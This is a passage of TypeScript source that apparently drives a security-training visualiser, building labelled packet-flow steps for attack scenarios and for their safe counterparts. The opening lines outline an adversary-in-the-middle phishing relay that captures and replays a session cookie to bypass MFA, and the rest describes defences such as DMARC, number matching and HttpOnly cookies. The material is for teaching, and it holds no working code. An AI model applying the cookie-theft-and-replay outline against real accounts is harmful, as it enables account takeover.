          mp(topo, "TCP + TLS via proxy", "TLS 1.3", client, proxy, `Padlock valid (${tel.tls}) — session terminates at attacker VPS`),
          mp(topo, "Relay to real IdP", "HTTPS 443", proxy, identity, "Password + MFA forwarded live to the genuine IdP"),
          mp(topo, "Session cookie issued", "Set-Cookie", identity, proxy, "ESTSAUTHPERSISTENT=… captured on the way back through the proxy"),
          mp(topo, "Cookie replay", "HTTPS 443", data, server, "Attacker imports cookie — mailbox opens, MFA never re-prompts"),
        ];
      }
      return [
        mp(topo, "DNS query", "DNS 53/UDP", client, dns, `${tel.dst} resolved • ${tel.bytes}`),
        mp(topo, "TCP SYN → SYN-ACK", "TCP 443", client, server, "Three-way handshake opens the connection"),
        mp(topo, "TLS ClientHello", "TLS 1.3", client, server, `SNI + cert shared (${tel.tls}) — check the registrable domain`),
        mp(topo, "HTTP request", "HTTPS", client, server, art),
        mp(topo, "Server-side processing", "App → DB", server, data, `${step.artifactTitle} executes server-side`),
        mp(topo, "Response + Set-Cookie", "HTTPS", server, client, "Session cookie issued — whoever holds it IS the session", "res"),
      ];
    }
  }
}

/** Benign counterpart: the same lifecycle working as designed. */
export function normalStepsFor(topo: TopoDef, meta: PhaseMeta): MicroPacket[] {
  const client = R(topo, "client");
  const dns = R(topo, "dns");
  const server = R(topo, "server");
  const data = R(topo, "data") ?? server;
  const gateway = R(topo, "gateway") ?? server;
  const identity = R(topo, "identity") ?? server;
  const phone = R(topo, "phone") ?? client;

  switch (meta.packetPattern) {
    case "smtp":
      return [
        mp(topo, "MAIL FROM (real sender)", "SMTP", server, gateway, "Sender domain aligns: SPF pass, DKIM valid signature"),
        mp(topo, "DMARC check", "DNS TXT", gateway, dns, "DMARC pass + alignment → policy satisfied"),
        mp(topo, "Deliver to inbox", "SMTP/IMAP", gateway, data, "Legitimate mail delivered; URL rewritten by gateway"),
        mp(topo, "Victim receives", "—", data, client, "User can verify sender + hover links safely"),
      ];
    case "push":
      return [
        mp(topo, "User starts real login", "HTTPS 443", client, identity, "Employee initiates sign-in themselves"),
        mp(topo, "Push with number matching", "Push", identity, phone, "App + location shown; user types the 2-digit number from the PC screen"),
        mp(topo, "Verify + approve", "Push approve", phone, identity, "Context matches the real session → session granted"),
      ];
    case "oauth":
      return [
        mp(topo, "Legit app requests low-risk scope", "HTTPS 443", client, identity, "Verified publisher, read-only scope"),
        mp(topo, "Admin consent workflow", "OAUTH", identity, identity, "SecOps reviews publisher + scopes before approval"),
        mp(topo, "Scoped token issued", "POST /token", identity, server, "Short-lived token, no Mail.ReadWrite, no offline_access"),
      ];
    case "exec":
      return [
        mp(topo, "Doc opens (macros blocked)", "MOTW policy", server, client, "Internet-origin .docm renders as text; macros never run"),
        mp(topo, "No child processes", "EDR/ASR", client, gateway, "Word cannot spawn PowerShell — nothing to fetch"),
        mp(topo, "User views bonus safely", "—", client, client, "Same document, zero execution"),
      ];
    case "arp":
      return [
        mp(topo, "ARP request", "ARP broadcast", client, gateway, "Who has 192.168.1.1? — the real gateway answers"),
        mp(topo, "DAI validates reply", "Switch policy", gateway, gateway, "Reply matches DHCP-snooping binding → accepted"),
        mp(topo, "Direct traffic", "Ethernet", client, server, "Packets go straight to gateway; TLS content stays encrypted end-to-end"),
      ];
    case "redirect":
      return [
        mp(topo, "Link preview expands URL", "HTTP HEAD", client, server, "Expander shows the true final domain before any click"),
        mp(topo, "Decision point", "—", client, client, "User sees the real destination and closes the tab"),
      ];
    case "dm":
      return [
        mp(topo, "Message from known contact", "Chat", server, client, "Verified sender, expected context, no password asks"),
        mp(topo, "Normal reply", "Chat", client, server, "Conversation stays in-app; passwords never shared to 'claim' anything"),
      ];
    case "beacon":
    case "exfil":
      return [
        mp(topo, "App polls its own server", "HTTPS 443", client, server, "Normal app traffic to the legitimate backend"),
        mp(topo, "200 OK response", "HTTPS", server, client, "Scoped, expected data only — no bulk export"),
      ];
    case "dns":
      return [
        mp(topo, "User checks public info", "Browser/OSINT", client, dns, "Normal DNS resolution for everyday browsing"),
        mp(topo, "Answer cached (TTL)", "DNS 53/UDP", dns, client, "Resolver caches the answer — no footprint on the target"),
      ];
    case "tls":
      return [
        mp(topo, "Legit site gets its cert", "TLS 1.3", server, dns, "Domain owner proves control; cert published to CT logs"),
        mp(topo, "Browser validates chain", "TLS verify", client, server, "Issuer + hostname + registrable domain all match"),
      ];
    case "http":
    default:
      return [
        mp(topo, "DNS query", "DNS 53/UDP", client, dns, "Real hostname resolved"),
        mp(topo, "TCP + TLS handshake", "TLS 1.3", client, identity, "Certificate validates the REAL registrable domain"),
        mp(topo, "HTTP request (prepared)", "HTTPS", client, server, "Input bound as data (prepared statements / escaped output)"),
        mp(topo, "App → DB (safe query)", "Parameterized", server, data, "Query logic cannot be rewritten by user input"),
        mp(topo, "200 + HttpOnly cookie", "Set-Cookie", server, client, "Secure; HttpOnly; SameSite — JS cannot steal it, proxy cannot replay it off-device"),
      ];
  }
}
